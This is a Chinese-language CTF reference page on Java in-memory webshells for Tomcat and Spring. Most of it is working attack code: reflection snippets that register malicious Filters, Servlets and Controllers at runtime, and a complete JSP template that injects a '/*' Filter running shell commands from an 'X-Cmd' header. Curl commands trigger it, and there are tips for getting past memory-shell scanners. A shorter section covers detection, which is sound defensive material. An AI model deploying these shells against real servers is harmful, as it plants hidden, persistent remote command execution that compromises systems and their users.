---
title: CTF Web - Java 内存马
categories: ["web"]
topics:
  - Tomcat 请求链
  - StandardContext 动态注册
  - Filter/Servlet/Listener 型内存马
  - Spring Controller 型内存马
  - Java Agent Instrumentation
  - 冰蝎与哥斯拉
  - 内存马检测与查杀
signals:
  - "javax.servlet"
  - "StandardContext"
  - "ApplicationFilterConfig"
  - "RequestMappingHandlerMapping"
  - "FilterDef"
  - "冰蝎"
  - "哥斯拉"
load_when: 已拿到 Java 代码执行/反序列化/JNDI/表达式注入，需要落内存马、改造请求链，或在流量排查中识别与查杀内存马时加载。
---
# Java 内存马

> **适用版本**: Tomcat 7–11（javax→jakarta 分界在 Tomcat 10）；Spring Framework 5.x/6.x、Spring Boot 2.x/3.x；JDK 8–21
> **最后更新**: 2026-11-29
> **覆盖**: Tomcat 请求链、Filter/Servlet/Listener 与 Spring Controller 动态注册、Agent 型、冰蝎/哥斯拉特征、检测查杀
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 某个路由**重启后消失**、运行期存在：典型内存马（注册在 `StandardContext`/`HandlerMapping`，未落盘）。
- 正常页面正常，未知路径返回异常 200/命令回显；`/*` Filter 会拦截所有请求，改变 404 行为。
- `/actuator/mappings` 出现运行期新增的 `HandlerMethod`，或 `/actuator` 直接暴露路由表。
- 反序列化/Fastjson/Log4j2/SpEL 已能执行 Java 代码但只能打一次，需要固化成可重复请求。
- 响应头 `Server: Apache-Coyote/1.1`、错误页暴露 Tomcat 版本，且存在 JSP 上传/写入。

### 5 分钟检查清单

```bash
curl -i --max-time 5 http://target.example/
curl -i --max-time 5 http://target.example/actuator/mappings
curl -i --max-time 5 http://target.example/no-such-path-xyz
# 已有代码执行时枚举：ctx.getFilterDefs()/findFilterMaps()/findChildren()/findServletMappings()
curl -s 'http://target.example/evil.jsp?op=ctx'
# 记录当前路由，重启/发布后再访问，判断是否只在内存
curl -s -o /dev/null -w '%{http_code}\n' http://target.example/shell
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 路由重启即失效，未落盘 | 内存马（Filter/Servlet/Listener/Controller） |
| 任意路径都进入同一段逻辑 | `/*` Filter 型，或 Valve 型 |
| `/actuator/mappings` 有新增 handler | Spring Controller 型 |
| 过滤器链出现匿名类/可疑类名 | Filter 型；用 scanner 看 `FilterDef.filterClass` |
| 无新路由但请求被改写 | Listener 型或 Valve/Agent 型 |
| 加密请求-响应、参数名固定 | 冰蝎/哥斯拉等工具马 |

## 核心知识点

### 1. Tomcat 请求链与可插入点

一次请求：`Connector → CoyoteAdapter → Engine → Host → StandardContext → StandardWrapper → Pipeline 上的 Valve → StandardContextValve → StandardWrapperValve.invoke`。由 `StandardWrapperValve` 内调 `ApplicationFilterFactory.createFilterChain(request, wrapper, servlet)`，每次请求现查 `filterMaps` 与 `filterConfigs` 串成 `ApplicationFilterChain`，再 `servlet.service()`。因此**运行期改 `filterDefs/filterMaps/filterConfigs/children/servletMappings` 立即生效，无需重启**。

关键字段（Tomcat 9 `StandardContext`）：`filterDefs`（`Map<String,FilterDef>` 定义）、`filterMaps`（`ContextFilterMaps` 决定 URL 匹配与顺序）、`filterConfigs`（`HashMap<String,ApplicationFilterConfig>`，`filterStart()` 时初始化）、`children`（`StandardWrapper` 即 Servlet 包装）、`servletMappings`（路径→wrapper 名）、`applicationEventListenersList`、`pipeline`。

### 2. 取得 StandardContext

```java
ServletContext sc = request.getServletContext();              // ApplicationContextFacade
Field f = sc.getClass().getDeclaredField("context"); f.setAccessible(true);
Object app = f.get(sc);                                      // ApplicationContext
Field f2 = app.getClass().getDeclaredField("context"); f2.setAccessible(true);
StandardContext ctx = (StandardContext) f2.get(app);
```

字段名随容器/包装层变化；Spring Boot 内嵌 Tomcat 有时需先反射 request 的 `request` 字段得 `org.apache.catalina.connector.Request` 再 `getContext()`。找不到就逐层打印 `getClass()` 与 `getDeclaredFields()`，不要硬编码一条链。

### 3. Filter 型内存马（最通用）

```java
FilterDef def = new FilterDef();
def.setFilterName("evilFilter"); def.setFilter(new EvilFilter());
ctx.addFilterDef(def);

FilterMap map = new FilterMap();
map.setFilterName("evilFilter"); map.addURLPattern("/*");
map.setDispatcher(DispatcherType.REQUEST.name());
ctx.addFilterMapBefore(map);

Constructor<ApplicationFilterConfig> ctor = ApplicationFilterConfig.class
    .getDeclaredConstructor(Context.class, FilterDef.class);
ctor.setAccessible(true);
ApplicationFilterConfig cfg = ctor.newInstance(ctx, def);

Field fc = StandardContext.class.getDeclaredField("filterConfigs"); fc.setAccessible(true);
((Map<String, ApplicationFilterConfig>) fc.get(ctx)).put("evilFilter", cfg);
```

`EvilFilter.doFilter` 里按 header/参数触发命令执行，**必须**在非触发路径调用 `chain.doFilter(request, response)`，否则整站异常、极易暴露。`addFilterMapBefore` 内部 `validateFilterMap`，`filterDefs` 无同名定义会抛异常。

### 4. Servlet 与 Listener 型

Servlet 型依赖 `Wrapper`：`Wrapper w = ctx.createWrapper(); w.setName("evil"); w.setServlet(new EvilServlet()); ctx.addChild(w); ctx.addServletMappingDecoded("/evil", "evil");`；`ctx.addServlet(name, servlet)` 在部分容器受限，失败回退 Wrapper。路径固定，隐蔽性弱于 `/*` Filter。

Listener 型用 `ctx.addApplicationEventListener(listener)`，实现 `ServletRequestListener` 在每请求 `requestInitialized` 触发。`ServletRequestEvent` 只给 `RequestFacade`，取响应需反射其 `request` 字段再 `getResponse()`，字段名随版本变，**需实测**。隐蔽但不改路由，回显麻烦，常做触发器。

### 5. Spring Controller 型

Spring Boot 链：`Connector → Valve → Listener → Filter → DispatcherServlet → HandlerInterceptor.preHandle → Controller → postHandle`。注册：

```java
WebApplicationContext wac = WebApplicationContextUtils
    .getWebApplicationContext(request.getServletContext());
RequestMappingHandlerMapping hm = wac.getBean(RequestMappingHandlerMapping.class);
RequestMappingInfo.BuilderConfiguration o = new RequestMappingInfo.BuilderConfiguration();
o.setPatternParser(hm.getPatternParser());        // Spring 5.3+ 必须
RequestMappingInfo info = RequestMappingInfo.paths("/shell")
    .methods(RequestMethod.GET, RequestMethod.POST).options(o).build();
Method m = EvilController.class.getMethod("shell", HttpServletRequest.class, HttpServletResponse.class);
hm.registerMapping(info, new EvilController(), m);
```

运行期加入 handler 表立即生效；重复路径抛 `Ambiguous mapping`；重启失效，`/actuator/mappings` 可枚举。非 Boot 的 Spring MVC 同样从 `WebApplicationContext` 取该 Bean。

### 6. Agent 型与 Valve 型

Agent 用 `Instrumentation`：`agentmain` 里 `addTransformer(transformer, true)`，命中 `ApplicationFilterFactory` 等类后 `retransformClasses`。`premain` 需 `-javaagent:`，`agentmain` 需 Attach API（同用户/JDK）。不改路由，检测看 JVM 参数、已加载 agent 与字节码差异，CTF 多作兜底。

Valve 型：`ctx.getPipeline().addValve(new ValveBase(){...})`，在 `invoke` 里处理再 `getNext().invoke(...)`；不写入 `filterDefs`，只查 Filter/Servlet/Listener 的 scanner 会漏，且跨容器兼容差。

### 7. 冰蝎 / 哥斯拉的落地形态

- Behinder：加密流量、动态密钥；内存马多为 Filter/Servlet，类名/参数随版本变。Godzilla：内置生成器，覆盖 Tomcat 三型与 Spring Controller/Interceptor，Filter 名常含随机串或 `shell`，`filterClass` 指向不存在的类。
- 判定核心不是名字，而是类在磁盘无 `.class`、ClassLoader 异常（`TemplatesImpl$TransletClassLoader`）、注册发生在运行期。

## 攻击链与解题流程

### Step 1：拿到一次 Java 代码执行

入口：反序列化（CC/CommonsBeanutils）、Fastjson/JNDI、Log4j2、SpEL/Groovy、JSP 上传、暴露的 Actuator。先确认可 `Runtime.exec` 或至少 `Class.forName`。只能读文件 → 找 JSP 写入；只能打一次反序列化 → 用 gadget 直接注册 Filter。

### Step 2：判断容器与包名

```bash
curl -s -i http://target.example/ | grep -i -E 'server|x-powered-by'
curl -s http://target.example/actuator/info
```

Tomcat 9- `javax.servlet`，Tomcat 10+ `jakarta.servlet`；Spring Boot 看 `/actuator` 与 `Whitelabel` 错误页。不确定时反射按类名加载，两个包名都试。

### Step 3：注册 Filter（首选）

把第 3 节代码嵌入可执行点（JSP/`TemplatesImpl` 字节码/表达式），然后 `GET /any` 带 `X-Cmd: id` 触发。失败分支：`NoSuchFieldException` → 字段名/层级错，打印 field 列表；`Filter mapping specifies an unknown filter name` → `FilterDef` 未加或名字不一致；无回显 → Filter 未命中（DispatcherType/URL 模式）、未放行 `chain.doFilter`、响应已提交；`ClassNotFoundException` → javax/jakarta 包名不符。

### Step 4：验证与固化

访问正常页面确认未破坏；重启/等 Pod 重建后再访问，失效即内存马。需持久化就落 JSP/class 或加 Agent；CTF 拿 flag 即可。

### Step 5：取数据

优先命令执行读 `/flag` 与环境变量；`SecurityManager`/反射受限时用 `ClassLoader` 资源、`getResourceAsStream`、已加载 Spring Bean。回显被过滤就写响应头/Cookie/静态文件或带外 DNS。

## 常见变体与绕过

- **Tomcat 10+**：`javax.servlet` 全换 `jakarta.servlet`；`ApplicationFilterConfig` 签名不变但 `Context` 类型变了。
- **Spring Boot 内嵌 Tomcat**：`request` 可能是 `RequestFacade`，反射 `org.apache.catalina.connector.Request` 再 `getContext()`；`filterConfigs` 可能在父类，遍历 `getSuperclass()`。
- **Controller 重复路径**：`Ambiguous mapping`，换路径或反射 `MappingRegistry` 注销（**需实测**）。
- **Interceptor/Agent 型**：Interceptor 可替换 `mappedInterceptors`（字段随版本变，**需实测**）；Agent `retransformClasses` 不能改签名/加字段，ASM 需 `COMPUTE_FRAMES` 否则 `VerifyError`。
- **查杀对抗**：scanner 依赖反射枚举，Valve/Agent 型可能漏报；以「磁盘无 class + 异常 ClassLoader」交叉验证。WebLogic/Undertow/Jetty 结构不同，不能照搬 Tomcat 字段。

## 工具与脚本模板

### 反射版 Filter 注入（JSP 片段）

```jsp
<%@ page import="java.lang.reflect.*,java.util.*,org.apache.catalina.core.*,org.apache.catalina.*" %>
<%! public static class F implements javax.servlet.Filter {
  public void doFilter(ServletRequest r, ServletResponse s, FilterChain c)
      throws java.io.IOException, javax.servlet.ServletException {
    String x = ((javax.servlet.http.HttpServletRequest) r).getHeader("X-Cmd");
    if (x != null) { Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", x});
      java.io.InputStream i = p.getInputStream(); byte[] b = new byte[4096]; int n;
      while ((n = i.read(b)) > 0) s.getWriter().write(new String(b, 0, n)); return; }
    c.doFilter(r, s);
  }
  public void init(javax.servlet.FilterConfig f) { } public void destroy() { }
} %>
<% ServletContext sc = request.getServletContext();
Field f1 = sc.getClass().getDeclaredField("context"); f1.setAccessible(true);
Object app = f1.get(sc);
Field f2 = app.getClass().getDeclaredField("context"); f2.setAccessible(true);
StandardContext ctx = (StandardContext) f2.get(app);
FilterDef d = new FilterDef(); d.setFilterName("xf"); d.setFilter(new F()); ctx.addFilterDef(d);
FilterMap m = new FilterMap(); m.setFilterName("xf"); m.addURLPattern("/*");
m.setDispatcher("REQUEST"); ctx.addFilterMapBefore(m);
Constructor<ApplicationFilterConfig> c = ApplicationFilterConfig.class
    .getDeclaredConstructor(Context.class, FilterDef.class); c.setAccessible(true);
ApplicationFilterConfig cfg = c.newInstance(ctx, d);
Field fc = StandardContext.class.getDeclaredField("filterConfigs"); fc.setAccessible(true);
((Map<String, ApplicationFilterConfig>) fc.get(ctx)).put("xf", cfg); %>
```

触发：

```bash
curl -s http://target.example/any -H 'X-Cmd: id'
```

### c0ny1 scanner

```bash
curl -s http://target.example/memshell_scanner.jsp   # 按页面提示扫描/查杀
```

特征：`FilterDef.filterClass` 磁盘无 `.class`；`Wrapper` 的 `servletClass` 与已加载类不一致；Listener 新增匿名/可疑实例；ClassLoader 为 `TemplatesImpl$TransletClassLoader` 或自定义 Loader。

### 哥斯拉/冰蝎

生成对应容器/类型的内存马，配置路径、密码、密钥后连接；菜单随版本变化，**需按目标容器实测**。

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| 把 `request.getServletContext()` 直接当 `StandardContext` | 类型是 Facade，必须反射内部 `context` 字段 |
| javax/jakarta 混用 | 看 Tomcat 版本或 `/actuator`；两个包名都试 |
| 注册后整站 500 | 十有八九没调 `chain.doFilter`；先在非触发分支放行 |
| `filterConfigs` 为空 | 未调 `filterStart()` 或字段在父类；逐级反射 |
| 重启后还有效 | 可能不是内存马，而是落盘 JSP/Agent；检查磁盘与 JVM 参数 |
| scanner 没扫到就认为安全 | 可能 Valve/Agent 型；检查 Pipeline 与 JVM agent |

## 进阶方向

- Agent 型：Attach API、`retransformClasses`、ASM 栈帧计算、持久化 agent jar。
- 内存马查杀：字节码比对、`ClassLoader` 溯源、磁盘/内存一致性校验。
- 跨容器：WebLogic `WebAppServletContext`、Undertow `DeploymentManager`、Jetty `ServletContextHandler`。
- 与反序列化 gadget 结合：一次性 payload 直接注册 Filter，减少落地文件。

## 参考来源

- [exp10it: Tomcat Filter 型内存马](https://exp10it.io/posts/tomcat-filter-memory-shell/) — 访问于 2026-11-29
- [c0ny1/java-memshell-scanner](https://github.com/c0ny1/java-memshell-scanner) — 访问于 2026-11-29
- [gv7.me: Filter/Servlet 型内存马的扫描抓捕与查杀](https://gv7.me/articles/2020/filter-servlet-type-memshell-scan-capture-and-kill/) — 访问于 2026-11-29
- [腾讯云: SpringBoot Controller 内存马](https://cloud.tencent.com/developer/article/2494386) — 访问于 2026-11-29
- [Tomcat 9: StandardContext API](https://tomcat.apache.org/tomcat-9.0-doc/api/org/apache/catalina/core/StandardContext.html) — 访问于 2026-11-29
- [BeichenDream/Godzilla](https://github.com/BeichenDream/Godzilla) — 访问于 2026-11-29
- [rebeyond/Behinder](https://github.com/rebeyond/Behinder) — 访问于 2026-11-29
